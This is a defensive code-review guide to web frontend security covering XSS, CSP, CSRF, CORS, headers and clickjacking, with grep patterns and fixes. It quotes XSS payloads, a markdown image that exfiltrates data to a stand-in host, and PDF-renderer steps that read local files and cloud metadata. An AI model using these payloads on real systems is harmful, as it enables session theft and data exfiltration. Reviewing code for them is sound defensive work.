# Web frontend, middleware and edge

**Load when:** the target renders HTML (server templates or SPA), sets HTTP headers or cookies, sits behind a CDN, reverse proxy or load balancer (also when the repo only holds nginx, Apache, Envoy or HAProxy configuration), accepts file uploads or file paths, handles money or limited resources (races), uses cryptography, or when reviewing error handling and logging. Pair it with access-control-and-apis.md and authn-sessions-tokens.md.

## Grep first (run from the repo root; confirm each hit in the section named)
```bash
rg -n '\.innerHTML *=|\.outerHTML *=|insertAdjacentHTML|document\.write|dangerouslySetInnerHTML|v-html|bypassSecurityTrust|\{@html|\|safe\b|mark_safe|html_safe|Html\.Raw|th:utext|template\.HTML\(|render_template_string\(|\{!! ' .   # §1. For each hit, open the function that BUILDS the HTML: is escaping its first step? Text from a model: are image addresses checked as well as links?
rg -n 'DOMPurify\.sanitize\(.*(ADD_TAGS|ADD_ATTR|ALLOW_UNKNOWN_PROTOCOLS|ALLOWED_URI_REGEXP)' .                 # §1 widened sanitizer
rg -n 'csrf_exempt|csrf\(\)\.disable|csrf: *false|verify_authenticity_token|IgnoreAntiforgeryToken' .        # §3
rg -n -i -e 'text/plain|x-www-form-urlencoded|type:\s*["\x27]\*/\*|get_json\(\s*force|x-http-method(-override)?|methodOverride|["\x27]_method["\x27]' -g '!*.md' -g '!*lock*' .   # §3 JSON APIs that also parse form or text bodies, or let a header or field change the method: reachable by a cross-site form
rg -n -i -e 'Cache-Control|s-maxage|stale-while-revalidate|proxy_cache|CacheControl|cache_page|@Cacheable|ResponseCache|expires_in|cdn-cache-control|surrogate-control' -g '!*.md' -g '!*lock*' .   # §12 where cache headers and cache rules are set: do authenticated responses say no-store or private?
rg -n -e "(?i)Access-Control-Allow-Origin['\"],\s*[a-zA-Z_]\w*\s*\)" -e "(?i)Access-Control-Allow-Credentials['\"],\s*['\"]?true" -e 'origin: *(true|\*)|CORS_ALLOW_ALL_ORIGINS|AllowAnyOrigin|endsWith\(.*origin' .   # §4 (header names in any case: Node code usually writes them lower-case)
rg -n 'redirect\(.*(req\.|request\.|params)|window\.location *= *.*(params|search|hash)' .                     # §7
rg -n -i -e '\b(next|target|dest|return_?to|redirect_?(to|url)?|goto|continue)\w*\s*=\s*.*(req|request|query|args|params|searchParams)\b' -e 'redirect\(\s*\w+\s*[,)]' .   # §7 target read into a variable first, then redirected
rg -n -i -e '(send_header|add_header|setHeader|set_header|writeHead|header)\(\s*["\x27](Location|Set-Cookie|Content-Disposition|Content-Type|Content-Security-Policy)' -e '["\x27](Location|Set-Cookie|Content-Disposition)["\x27]\s*[,:\]]' -e 'Content-Disposition["\x27]?\s*[,:]\s*["\x27]?inline' .   # §2, §5, §7, §10 hand-written response headers: no framework sets cookie flags, nosniff or attachment for you
rg -n -i -e '(secure|httponly)["\x27]?\s*[=:]\s*[^,\n]*(env|debug|prod|config|settings)' -e '(secure|httponly)\s*["\x27]?\s*(if|\?|&&)\s' -e '\b(if|unless)\b[^\n]{0,80}(env|debug|prod)[^\n]{0,80}(secure|httponly)' .   # §5 cookie flag set only when an environment/debug/config value says so (authn-sessions-tokens.md §8)
rg -n "addEventListener\(['\"]message|postMessage\(.*['\"]\*['\"]" .                                         # §8
rg -n 'sendFile\(|send_file\(|res\.download\(|os\.path\.join\(.*request|filepath\.Join\(.*r\.|extractall\(|ZipInputStream|AdmZip|unzipper' .   # §10
rg -n '_\.(merge|defaultsDeep|set)\(|[$]\.extend\( *true|deepmerge|deep-extend|Object\.assign\(\w+, *req\.' .  # §14a
rg -n -i 'puppeteer|playwright|wkhtmltopdf|weasyprint|pdfkit|html-pdf|dompdf|mpdf|tcpdf|snappy|wicked_pdf|pdfcrowd|gotenberg' .   # §1 PDF renderers: who sets the HTML, and who sets the options?
rg -n 'csv\.writer|fputcsv|json2csv|unparse\(|CSVPrinter|exceljs|openpyxl' .                                  # §14b
rg -n 'ECB|Math\.random\(|verify *= *False|rejectUnauthorized: *false|InsecureSkipVerify: *true|createCipher\(' .   # §15
rg -n 'except *(Exception)?:\s*(pass|return True)|catch *\([^)]*\) *\{\s*\}|DEBUG *= *True|stack: *err\.stack|res\.(send|json)\(err\)' .   # §16
rg -n -U -i -e 'catch[^{\n]*\{[^}]{0,200}(allow\w*|ok|valid|authori[sz]ed|safe|pass\w*)["\x27]?\s*[:=]\s*true' -e 'catch[^{\n]*\{\s*\n?\s*(return\s+true|next\(\))' -e 'except[^\n]*:\s*\n[^\n]*\n?[^\n]*return\s+True' .   # §16 a check that answers "allowed" when it throws (fail open), including `catch {` with no binding and bodies on the next line
rg -n -i '\b(console|logger|log)\.(log|info|debug|warn|error)\(.*(password|secret|token|authorization)' .   # §16
rg -n -i -e 'autoindex\s+on|Options\s+([^\n#]*\s)?\+?Indexes\b|serve-index|serveIndex\(|UseDirectoryBrowser|directoryBrowse\s+enabled="true"|dir-listing\.activate|<param-name>listings|file_server\s+browse|show_indexes\s*[=:]\s*True|http\.FileServer(FS)?\(' -e 'express\.static\(\s*["\x27]?(\.|/|__dirname|process\.cwd\(\))["\x27]?\s*[,)]' .   # §17 directory listing switched on (Go lists by default), or the project folder itself served
rg --files --hidden -g '!.git' -g '!**/node_modules/**' . | rg -i '\.(bak|old|orig|save|swp|swo|sql|dump|sqlite3?|har|pem|key|p12|pfx|7z|rar|tgz|zip|map)$|~$|(^|/)(phpinfo|info|adminer|install|test)\.php$|(^|/)\.(env|htpasswd|DS_Store|git-credentials)(\.[a-z]+)?$'   # §17 backups, dumps, keys and leftovers: does any of them reach the published folder or the image?
rg -n -i -g '*Dockerfile*' '^(COPY|ADD)\s+(--\S+\s+)*\./?\s+\S*(html|www|public|htdocs|webroot)' .   # §17 the whole project copied into the web root
rg -n -i -e 'sourcemaps?["\x27]?\s*[:=]\s*["\x27]?(true|inline)|productionBrowserSourceMaps|GENERATE_SOURCEMAP|sourceMappingURL|devtool\s*:\s*["\x27][\w-]*source-map' -e 'TraceEnable\s+(on|extended)|allowTrace\s*=\s*"true"' -e '<!--[^>\n]{0,200}(todo|fixme|passw|secret|token|internal|staging|admin)' -g '!*.md' -g '!*lock*' -g '!**/node_modules/**' .   # §17 source maps, TRACE, telling HTML comments
rg -n -i -e '\bssi\s+on\b|ssi_types|mod_include|XBitHack|Options\s+([^\n#]*\s)?\+?Includes(NOEXEC)?\b|server-parsed|AddOutputFilter\s+INCLUDES|<!--#(include|exec|echo|set|config)|<esi:|do_esi|Surrogate-Control[^\n]*ESI' -g '!*.md' .   # §18 server-side and edge includes
rg -n -i -e 'target\s*=\s*\{?\s*["\x27]_blank' -e 'window\.open\(' -g '!*.md' . | rg -v -i 'noopener|noreferrer'   # §19 new tab without noopener: is the address foreign or from a user?
rg -n -i -e 'rel\s*=\s*["\x27]([^"\x27]*\s)?opener\b' .   # §19 the handle given on purpose
rg -n -i -e '\b(setHeader|set_header|add_header|send_header|addHeader|appendHeader|header|writeHead|Header\(\)\.(Set|Add)|headers\.(set|append|add))\([^\n]*(\$\{|["\x27]\s*[+.]\s*[$\w]|%\s*\(?\w+\)?\s*\)|\.format\(|\bf["\x27][^"\x27\n]*\{)' -e '["\x27](Content-Disposition|Location|Set-Cookie|Link|Content-Type)["\x27]\]?\s*[:,=]\s*(\bf["\x27][^\n]*\{|`[^`\n]*\$\{|["\x27][^"\x27\n]*["\x27]\s*[+%])' .   # §20 header value joined from text: can a user put a line break or a quote in it?
rg -n -i -e 'smtplib|sendmail|nodemailer|PHPMailer|MimeMessage|SmtpClient|smtp\.SendMail|ActionMailer|imaplib|imap_open|ImapFlow|\bmail\(\s*[$]' -e '["\x27`](Subject|To|Cc|Bcc|From|Reply-To):\s*(\$\{|["\x27]\s*[+.]|%s|\{\w)' -e '(data|event):\s*(\$\{|\{\w|%s)' -g '!*.md' -g '!*lock*' .   # §20 mail and event streams: fields set one by one, or text joined?
rg -n -i -e '<style[^>]*>[^<\n]*(\{\{|\$\{|<%)' -e 'style\s*=\s*["\x27`][^"\x27`\n]*(\{\{|\$\{|<%)' -e 'cssText\s*=|insertRule\(|custom_?css|theme_?css' -g '!*.md' .   # §21 user text inside CSS
rg -n -e 'ng-app|\$compile\(|\$interpolate\(|\$parse\(|Vue\.compile\(|\bx-html\b|template:\s*[^\n]*(innerHTML|\$\{|["\x27]\s*\+)' -e 'window\.\w+\s*(\|\||\?\?)\s*[\w{\["\x27]' -e 'SANITIZE_(DOM|NAMED_PROPS)\s*:\s*false' -g '!*.md' -g '!*.min.js' .   # §22 browser templates built from data; globals that HTML can overwrite
rg -n -i -e 'jsonp|[?&]callback=|(query|args|params|GET)\W{1,4}(callback|jsonp)\b' -g '!*.md' -g '!*lock*' .   # §23 JSONP
rg -n -i -e '\b(fetch|axios|ky|got|request|(axios|api|http|client|[$]http)\.\w+)(<[^>\n]*>)?\(\s*(`[^`\n]*/\$\{|["\x27][^"\x27\n]*/["\x27]\s*\+)' -g '*.ts' -g '*.tsx' -g '*.js' -g '*.jsx' -g '*.vue' -g '*.svelte' . | rg -v 'encodeURIComponent'   # §24 value placed in the path of the app's own API call: from the page address?
rg -n -e 'serviceWorker\.register\(|importScripts\(|caches\.(open|match)\(|Service-Worker-Allowed|workbox' -g '!*.md' -g '!*lock*' .   # §25 service workers: which answers are stored, what happens at logout?
rg -n -i -e 'allowedHosts["\x27]?\s*[:=]\s*(true|\[?\s*["\x27]all)|disableHostCheck|DANGEROUSLY_DISABLE_HOST_CHECK' -e '(listen|bind|serve|host|addr)\w*\W[^\n]{0,60}["\x27](127\.0\.0\.1|localhost)' -g '!*.md' -g '!*test*' .   # §26 local services: is the Host header checked, is there a login?
rg -n -e '\.normalize\(\s*["\x27]NF|unicodedata\.normalize|Normalizer\.normalize|NormalizationForm|norm\.NFK?[CD]|unicode_normalize|Normalizer::normalize' -e '(?i)(e?mail|user_?name|login)\w*\)?\.?(to_?lower|to_?upper|casefold|downcase|upcase)' -e '(?i)(strtolower|strtoupper|ToLower|ToUpper|lower|upper)\([^)\n]*(mail|user_?name|login)' .   # §27 conversion: before or after the check? same rule as the database?
rg -n -i -e 'launchdarkly|unleash|flagsmith|growthbook|configcat|openfeature|feature_?(flag|toggle|gate)s?\b|is_?(feature_?)?enabled\(|[?&"\x27]ff_' -g '!*.md' -g '!*lock*' .   # §28 flags: which one guards a login, permission, limit or payment?
rg -n -e 'WebAssembly\.|wasm-bindgen|wasm-unsafe-eval|wasmtime|wasmer|wasmedge|wazero|EM_ASM|\.wasm\b|WASI' -g '!*.md' -g '!*lock*' .   # §29 WebAssembly
rg -n -e '<(svelte:element|component)\b' -e '\bconst\s+(Tag|Component|As|Element)\s*=\s*[^"\x27\n]*\b(props|params|query|data|searchParams)\b' -e '\{\.\.\.\s*\w*(user|data|attrs|query|params)\w*' -g '!*.md' -g '!*lock*' .   # §1 tag name, component or attribute names taken from data
rg -n -U -e 'createPolicy\([^)]*\{[^}]*createHTML:\s*\(?\w+(\s*:\s*\w+)?\)?\s*=>\s*\w+\s*[,}]' -g '!*.md' .   # §2 Trusted Types policy that returns its input unchanged
rg -n -i -e '\bsharp\(|MagickImage|MiniMagick|Imagick|wand\.image|Image\.open\(|ImageResponse|satori|resvg|rsvg|ghostscript|exiftool|ffmpeg' -g '!*.md' -g '!*lock*' .   # §10 image, video and document decoders: which formats, which size limits, which version?
rg -n -e 'proxy_pass\s+[^;]*\$(uri|document_uri)\b' -e '(return|rewrite|add_header|proxy_set_header)\s[^;]*\$(uri|document_uri)\b' -e 'proxy_pass\s+[^;]*\$([1-9]|\w*(path|rest|tail)\w*)\b' -g '!*.md' .   # §11 nginx: decoded path copied into an upstream request, redirect or header
rg -n -i -e 'proxy_set_header\s+(Upgrade\s+\$http_upgrade|Connection\s+\$http_connection)' -e 'SSLEngine\s+optional' -e '\bh2c\b' -g '!*.md' -g '!*lock*' .   # §11 the client's own Upgrade header sent on; back ends that speak h2c
rg -n -i -e '^\s*ProxyRequests\s+On' -e 'allow_connect"?\s*:\s*true' -e 'dynamic_forward_proxy|connect_matcher' -e '^\s*http_access\s+allow\s+all' -g '!*.md' .   # §11 proxy that relays to any destination
rg -n -U -e 'location\s+(\^~\s+)?/[^\s{]*[^/\s{]\s*\{[^}]*\balias\s+[^;]*/;' -e 'RewriteRule\s+\S+\s+"?(/|%\{DOCUMENT_ROOT\})\S*\$[0-9]' -g '!*.md' .   # §11 nginx alias without matching slashes; Apache rewrite that builds a file path from the address
rg -n -e 'drop_invalid_header_fields|desync_mitigation_mode|resource\s+"aws_(lb|alb)"' -g '*.tf' .   # §11 AWS load balancer without the two settings = finding candidate
rg -n -e '["\x27]use cache' -e '\b(unstable_cache|cachedEventHandler|defineCachedEventHandler|cachedFunction|defineCachedFunction)\(' -e '\b(swr|isr)\s*:' -g '!*.md' -g '!*lock*' .   # §12 framework caches: is every input (user, tenant, locale, draft) in the key?
rg -n -i -e '(Math\.(round|floor|ceil)|toFixed|\bround|parseFloat|float)\(.{0,60}(amount|price|total|rate|fee|cent)' -e '(amount|price|total|fee)\w*\s*\*\s*100\b' -g '!*.md' -g '!*test*' .   # §14 rounding of money
rg -n -i -e '(seen|used|processed|unique|exists|has|dedup)\w*\W{0,12}[^\n]{0,30}\b(signature|sig)\b' -e 'node-forge' -g '!*.md' .   # §15 signature used as a unique ID; hand-made or pure-JavaScript signature checks
rg -n -i -e 'ml_?-?(kem|dsa)|kyber|dilithium|RSA-OAEP|createECDH|generateKeyPair' -g '!*.md' -g '!*lock*' .   # §15 public-key use: inventory for the post-quantum change (information, not a finding)
rg -n -U -i -e '(is_?|has_?)(installed|configured|initiali[sz]ed|set_?up|locked|enabled|admin)\w*\b[^\n]{0,80}catch' -e 'catch[^{\n]*\{\s*return\s+(false|null)' -e 'except[^\n]*:\s*\n\s*return\s+(False|None)' -g '!*.md' .   # §16 an error read as "no": keep only hits where "no" opens something (setup page, unlock)
rg -n -U -g '*.{js,ts,jsx,tsx,mjs,vue,svelte,html,php}' -g '!node_modules' -e '(innerHTML|outerHTML)\s*\+?=\s*`[^`]*\$\{' -e 'insertAdjacentHTML\([^`;]*`[^`]*\$\{' .   # HTML templates over several lines: is every ${...} escaped?
rg -n -i -g '*policy*.xml' -e 'domain="(coder|delegate|path)"[^>]*rights="[^"]*(read|write)|rights="[^"]*(read|write)[^>]*domain="(coder|delegate|path)"' .   # ImageMagick: which formats and paths are switched on (§10)
rg -n -g 'next.config.*' -g 'nuxt.config.*' -g 'vercel.json' -g 'netlify.toml' -g '_redirects' -e '(destination|to|dest)["\x27]?\s*[:=]\s*["\x27`]https?://[^"\x27`/]*(:[a-zA-Z]|\$|\*)' .   # rewrite whose host comes from the address: open proxy on your own origin
```

Labels: A05:2025 Injection incl. XSS (A03:2021); A02:2025 Misconfiguration (A05:2021); A01:2025 for CORS, open redirect and path traversal; A04:2025 Crypto (A02:2021); A06 Insecure Design (races); A08 Integrity (SRI); A09 Logging and Alerting; **A10:2025 Mishandling of Exceptional Conditions** (new). CWE-79, 352 (#3 in 2025), 22, 601, 434, 444, 942, 1021, 362/367, 327/329/330/338, 209, 117, 532, 636, 703/754/755. ASVS `v5.0.0`: V1, V3, V5, V11, V12, V16.

Frameworks escape by default, so **most real XSS goes through a named opt-out API**. Grep the escape hatches, then check whether user data reaches them unsanitized.

---

## 1. XSS: stored, reflected, DOM

**Exploit.** Stored: a comment, profile name, filename, markdown or SVG upload runs script for every viewer (session or token theft, actions as the victim, keylogging). Reflected: `?q=<script>` echoed into the page. DOM: client JS reads `location.hash`/`search`, `postMessage` data, `document.referrer` or `window.name` and writes it to a sink. Payloads that survive naive filters: `<img src=x onerror=...>`, `<svg onload>`, `javascript:` URLs in `href`, attribute breakouts `" autofocus onfocus=`, and template-injection payloads `{{constructor.constructor('alert(1)')()}}` in client-side template engines.

**Sinks (grep).**
```
rg -n "\.innerHTML *=|\.outerHTML *=|insertAdjacentHTML|document\.write(ln)?\(|\beval\(|new Function\(|setTimeout\(['\"\`]|setInterval\(['\"\`]|\.html\(|[$]\(.*\+|createContextualFragment|srcdoc *=" .
rg -n "dangerouslySetInnerHTML|v-html|bypassSecurityTrust(Html|Script|Url|ResourceUrl|Style)|\[innerHTML\]|ElementRef.*nativeElement|\{@html|\|safe\b|mark_safe|\{% *autoescape +off|\{!! |<%==|raw\(|html_safe|Html\.Raw|th:utext|template\.HTML\(|text/template|render_template_string\(|Markup\(" .
rg -n '\.(href|src|action|formAction) *= *[A-Za-z_]|setAttribute\(.(href|src|action|formaction)' .   # address from data: scheme checked?
rg -n "href=\{|:href=|\[href\]=|location(\.href)? *=|window\.open\(|\.src *=.*(location|search|hash|params)" .
```
**Fix.**
- Prefer `textContent`, framework interpolation (`{value}`, `{{ value }}`), and `setAttribute` on safe attributes.
- Encode for the context: HTML body, attribute, JS string, URL and CSS each need different encoding. Don't interpolate user data into `<script>` blocks; use a JSON data island (`<script type="application/json">` with `<` escaped) and `JSON.parse`.
- When HTML is required, use DOMPurify (client) or a maintained allowlist sanitizer (server: `bleach` is deprecated, so verify current alternatives such as `nh3`; Java OWASP HTML Sanitizer). Sanitize as close to the sink as possible.
- URLs: allow only `http:`, `https:`, `mailto:`. Parse with `new URL()` and check `.protocol`.
- Go: `html/template`, never `text/template` for HTML. Flask: never `render_template_string(user_input)` (SSTI → RCE).
```jsx
// VULNERABLE
<div dangerouslySetInnerHTML={{ __html: comment.body }} />
<a href={user.website}>site</a>                               // javascript:alert(1)
// FIXED
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(comment.body) }} />
const safe = (u => { try { return ['http:','https:'].includes(new URL(u).protocol) ? u : '#'; } catch { return '#'; } })(user.website);
<a href={safe} rel="noopener noreferrer">site</a>
```
Markdown renderers: disable raw HTML (`html: false` in markdown-it; `sanitize` or rehype-sanitize), and check the link and image schemes they allow.

**Helpers that build HTML.** The sink is often harmless to look at: `dangerouslySetInnerHTML={{ __html: formatNote(text) }}`. Open `formatNote` and look for escaping as its **first** step, before it adds its own tags (line breaks, links, highlights). Escaping afterwards, or only in one branch, is stored XSS. If the text comes from a language model, also check whether the result can contain an image: the browser loads an image address without a click, so `![x](https://evil.example/?d=<data>)` sends data out. Allow images only from a fixed list of hosts, and treat links the same way (llm-and-ai-apps.md §2).

**DOMPurify pitfalls (each is a finding when user data flows through).**
- Config widens the allowlist: `ADD_TAGS: ['script'|'iframe']`, `ADD_ATTR: ['onclick'...]`, `ALLOWED_URI_REGEXP` that admits `javascript:`, `ALLOW_UNKNOWN_PROTOCOLS: true`, `WHOLE_DOCUMENT`/`FORCE_BODY` changes without review, hooks (`addHook`) that re-add attributes.
- **Mutating after sanitizing** (string replace, markdown/template processing, `innerHTML` of a different context such as inside `<svg>`/`<math>`/`<noscript>`/`<textarea>`) re-opens mutation XSS: sanitize last, insert immediately.
- Server-side DOMPurify on `jsdom`/`linkedom`: the DOM implementation must match browser parsing; outdated versions have had bypasses. Keep DOMPurify current (check its advisories).
- Sanitized HTML used in a *template* context (Angular/Vue/handlebars) can still trigger template injection: `SAFE_FOR_TEMPLATES: true` or don't mix.
- `RETURN_TRUSTED_TYPE` with a Trusted Types policy is the clean way to combine with §2.

**SVG uploads.** SVG is XML that can carry `<script>`, `on*` handlers, `<foreignObject>` HTML and external entity references. Served inline from your origin (`Content-Type: image/svg+xml`, or opened directly) it is stored XSS; via `<img src>` scripts don't run. Fix: convert to PNG server-side, or sanitize with an SVG profile (`DOMPurify.sanitize(svg, {USE_PROFILES: {svg: true, svgFilters: true}})`), and serve user files from a sandbox domain with `Content-Disposition: attachment` and `Content-Security-Policy: default-src 'none'; style-src 'unsafe-inline'; sandbox`.

**Server-side HTML in emails and PDFs.** User fields interpolated into HTML email templates (unescaped `{{{name}}}`, `|safe`) enable phishing content and, in webmail that renders it, XSS. HTML-to-PDF/image renderers (headless Chrome/Puppeteer/Playwright, wkhtmltopdf, WeasyPrint, Prince) execute or fetch whatever the HTML says. Attacker steps: 1) put `<iframe src="file:///etc/passwd">`, `<img src="http://169.254.169.254/latest/meta-data/">` or `<script>fetch('http://internal/')...</script>` in an invoice note or profile name; 2) trigger "Download PDF"; 3) read the local file or metadata in the rendered PDF. Fix: escape template variables (auto-escaping engines, no triple-stash); render PDFs from escaped templates with JavaScript disabled, no `file://`, network access blocked or limited to an allowlist (request interception in Puppeteer/Playwright; `--disable-local-file-access`-style options in wkhtmltopdf, verify per tool), in a sandboxed container without cloud credentials (SSRF rules in access-control-and-apis.md §8).

**Options of the PDF renderer.** Command flags, header and footer addresses, page size or `<meta>` options that come from the request let a user switch local files or the network back on. Options are constants in your code. The library's fetch hook refuses `file:` and private addresses (WeasyPrint `url_fetcher`, Dompdf remote access off; verify the name for your version). **Test:** an invoice note with an `<img>` to a local test server → the server receives no request.

**Tag, attribute or component names from data (CWE-79).** Escaping protects text, not structure. If a stored value picks the tag (`<Tag>` in JSX, `<component :is>`, `<svelte:element>`) or a whole object is spread into an element (`<div {...block.attrs}>`), the user can choose `script` or `iframe`, or add an event handler or `dangerouslySetInnerHTML`. Fix: a fixed map from allowed names to tags (`{ h2: "h2", p: "p" }[name] ?? "p"`), single named props in place of the spread, URL props through the scheme check above. The same check covers prefetching link components: some frameworks load the target without a click. **Test:** a block with tag `iframe` and attribute `onclick` renders as the default tag without the attribute.

## 2. Content Security Policy (strict) and Trusted Types

**Exploit avoided.** CSP limits what injected markup can execute. Allowlist-based CSPs (`script-src 'self' cdn.example.com`) are usually bypassable through JSONP or old Angular on allowed hosts. `'unsafe-inline'` voids the protection.

**Recommended (OWASP), sent as a header:**
```
Content-Security-Policy: script-src 'nonce-{RANDOM}' 'strict-dynamic'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'; report-uri https://example.com/csp-reports; report-to csp
Reporting-Endpoints: csp="https://example.com/csp-reports"
```
Add `require-trusted-types-for 'script'` once the app is Trusted-Types-clean (roll it out in Report-Only first). For old browsers you may append `https: 'unsafe-inline'` to `script-src`: browsers that support nonces/`'strict-dynamic'` ignore both, so this is not the `'unsafe-inline'` finding below.
Hash-based variant for static pages: `script-src 'sha256-...' 'strict-dynamic'`. Rules:
- The nonce is ≥128 bits from a CSPRNG and **fresh per response**. A static or cached nonce is a finding.
- A page that contains a nonce is sent with `Cache-Control: no-store`. A copy from a CDN, the server cache or the browser's disk cache brings an old, known nonce back.
- `'strict-dynamic'` also trusts scripts that a trusted script inserts. Libraries that take `<script>` out of an HTML string and run it (jQuery `.html()`, `.append()`) therefore undo the policy: pair it with Trusted Types and do not pass user HTML to them.
- `form-action`, `base-uri` and `frame-ancestors` do **not** fall back to `default-src`: name each one. `frame-ancestors` is ignored in `<meta>`.
- Send `report-uri` alongside `report-to` for older browsers (`report-uri` is deprecated). Roll out with `Content-Security-Policy-Report-Only` first.
- **Trusted Types** (`require-trusted-types-for 'script'`) makes DOM sinks reject plain strings. Supported in the current versions of all major browsers since February 2026 (MDN Baseline "newly available"); older browsers ignore it, so it stays a second layer. Create policies centrally (`trustedTypes.createPolicy('default', { createHTML: s => DOMPurify.sanitize(s) })`). A policy that returns its input (`createHTML: s => s`) switches the protection off for everything that passes through it, and as the `default` policy for the whole page: that is a finding. So is a policy left in Report-Only for good.

**Indicators.** `'unsafe-inline'` (without a nonce/hash) or `'unsafe-eval'` in `script-src`; `*`, `data:` or `https:` in `script-src`; no `object-src`/`base-uri`/`form-action`; CSP only in `<meta>`; a nonce constant in config; no CSP at all on an app with user content.

## 3. CSRF (CWE-352)

**Exploit.** A cross-site form or `fetch` with cookies triggers state changes (email change, transfer, admin action). GET endpoints that change state are exploitable even under `SameSite=Lax`. Login CSRF logs the victim into the attacker's account. XSS defeats every CSRF control.

**Indicators.**
```
rg -n "csrf_exempt|@csrf\.exempt|csrf\(\)\.disable|csrf\(csrf *-> *csrf\.disable|csrf: *false|skip_before_action :verify_authenticity_token|protect_from_forgery.*null_session|withNoXsrfProtection|VerifyCsrfToken.*except|IgnoreAntiforgeryToken|app\.(get|all)\(.*(delete|update|transfer|change)" .
```
**Fix (layered).**
1. **Fetch Metadata** as the primary check: for non-safe methods accept only `Sec-Fetch-Site: same-origin` (and `none`, a user-typed navigation); reject `cross-site`, and `same-site` too unless you deliberately trust sibling subdomains. Fall back to an exact `Origin` (then `Referer`) match for older browsers. Never allowlist `Origin: null`. Add `Vary: Sec-Fetch-Site, Origin`. Go 1.25+ ships `http.CrossOriginProtection`.
   ```js
   const SAFE = new Set(['GET','HEAD','OPTIONS']);
   app.use((req, res, next) => {
     if (SAFE.has(req.method)) return next();
     const site = req.get('Sec-Fetch-Site'), origin = req.get('Origin');
     if (site) return (site === 'same-origin' || site === 'none') ? next() : res.sendStatus(403);
     if (origin) return ALLOWED.has(origin) ? next() : res.sendStatus(403);   // exact match; 'null' never allowed
     next();   // neither header (very old client): rely on the token from step 2
   });
   ```
2. Tokens: a synchronizer token (stateful), or a **signed** double-submit for stateless apps (HMAC-SHA-256 over session ID + random value with a server secret, length-prefixed, constant-time compare, sent in a header or field). Naive double-submit (cookie == header) can be forged by anyone who can write cookies from a sibling subdomain.
3. `SameSite=Lax/Strict` is defence in depth only, because sibling subdomains are same-site.
4. Never change state on GET. Use a pre-session token for login forms, then rotate the session after login.
`csrf.disable()` is acceptable only for APIs that use no ambient credentials (no cookies, bearer header only). Verify that before dismissing.

**Cookie-authenticated JSON APIs.** "It only accepts JSON, and a form cannot send JSON" is true only if the server enforces it. Check each of these:
- The handler parses the body whatever the `Content-Type` says (`get_json(force=True)`, a JSON parser registered for `*/*`, `JSON.parse` on a text body). A cross-site form with `enctype="text/plain"` and a field named `{"amount":100,"x":"` with value `"}` produces a valid JSON body, with cookies and no preflight.
- The framework binds form fields and JSON to the same handler or DTO, so a plain form post works.
- A method-override header or `_method` field turns an allowed POST or GET into PUT or DELETE (access-control-and-apis.md §15).
- State-changing GET routes, including GraphQL queries over GET (access-control-and-apis.md §11).
- CORS reflects the origin with credentials (§4), so the preflight for a real JSON request succeeds anyway.
- `SameSite=None` on the session cookie, or reliance on the browser default.
Require `Content-Type: application/json` exactly (415 otherwise) and still apply the Fetch Metadata or token check above. A required custom header (`X-Requested-With`) forces a preflight but only helps while CORS stays strict.

## 4. CORS misconfiguration (CWE-942)

**Exploit.** The server reflects any `Origin` into `Access-Control-Allow-Origin` with `Access-Control-Allow-Credentials: true`, so `evil.com` reads authenticated API responses. A suffix or regex check (`endsWith('example.com')` matches `evilexample.com`; an unescaped `.` in `^https://app.example.com$` matches `appXexample.com`; a missing `$` matches `example.com.evil.net`). `null` allowed: a sandboxed iframe sends `Origin: null`. Trusting all subdomains means one XSS on any subdomain owns the API.

**Indicators.**
```
rg -n "Access-Control-Allow-Origin.*(req\.headers\.origin|request\.headers\[.origin|getHeader\(.Origin)|origin: *(true|\*|\(origin, *cb\) *=> *cb\(null, *true\))|allowedOriginPatterns|CORS_ORIGIN_ALLOW_ALL *= *True|CORS_ALLOW_ALL_ORIGINS|AllowAnyOrigin\(\).*AllowCredentials|endsWith\(.*origin|origin.*\.match\(|'null'" .
rg -n -e "Access-Control-Allow-Origin['\"],\s*[a-zA-Z_]\w*\s*\)" -e "Access-Control-Allow-Credentials['\"],\s*['\"]?true" .   # header set from a variable (reflected origin) + credentials
```
**Fix.** Compare against an exact-match allowlist `Set`. Add `Vary: Origin`. Never combine `*` with credentials (browsers block it, but reflecting is worse). Don't allow `null`. Keep CORS off on endpoints that don't need it. CORS is not authorization; server-side checks still apply.
```js
const ALLOWED = new Set(['https://app.example.com']);
app.use(cors({ origin: (o, cb) => cb(null, !!o && ALLOWED.has(o)), credentials: true }));
```

## 5. Security headers (OWASP HTTP Headers CS)

| Header | Value |
|---|---|
| Strict-Transport-Security | `max-age=63072000; includeSubDomains; preload` (submit to the preload list only when all subdomains are HTTPS) |
| Content-Security-Policy | strict policy above |
| X-Content-Type-Options | `nosniff` |
| X-Frame-Options | `DENY` (legacy; CSP `frame-ancestors` is preferred) |
| Referrer-Policy | `strict-origin-when-cross-origin` (`no-referrer` on pages with tokens in the URL) |
| Permissions-Policy | `geolocation=(), camera=(), microphone=()` (extend as needed) |
| Cross-Origin-Opener-Policy | `same-origin` |
| Cross-Origin-Resource-Policy | `same-site` (or `same-origin`) |
| Cross-Origin-Embedder-Policy | `require-corp` only if you need cross-origin isolation; it can break embeds (`credentialless` is softer) |
| X-XSS-Protection | `0` (or omit; the legacy auditor introduced bugs) |
| Cache-Control | `no-store` on sensitive responses; `private` on user-specific ones (`no-cache` still stores) |
| Clear-Site-Data | `"cache","cookies","storage"` on logout |
| Remove | `X-Powered-By`, `X-AspNet-Version`, `X-AspNetMvc-Version`; make `Server` non-informative |

Indicators: no Helmet or equivalent middleware (`helmet()`, Django `SecurityMiddleware` + `SECURE_*` settings, Spring `headers()`), `app.disable('x-powered-by')` missing, HSTS on HTTP responses only, or headers set only on some routes.

**Cookies and headers that depend on the environment.** Cookie flags (`Secure`, `HttpOnly`, `SameSite`), HSTS or CSP that are added only when an environment, debug or config value says "production" are a finding unless the default is secure: the flag is on unless explicitly disabled for local development. Check what the response looks like with the variable unset. Fix verification: a test with the variable unset (and with an unexpected value) asserts the flags on `Set-Cookie`. Detail: authn-sessions-tokens.md §8.

## 6. Clickjacking (CWE-1021)

**Exploit.** The attacker frames a sensitive page (settings, payments, OAuth consent) under a decoy UI and tricks the user into clicking. **Fix:** `Content-Security-Policy: frame-ancestors 'none'` (or `'self'`/an explicit list) plus `X-Frame-Options: DENY`. JS frame-busting is not a control.

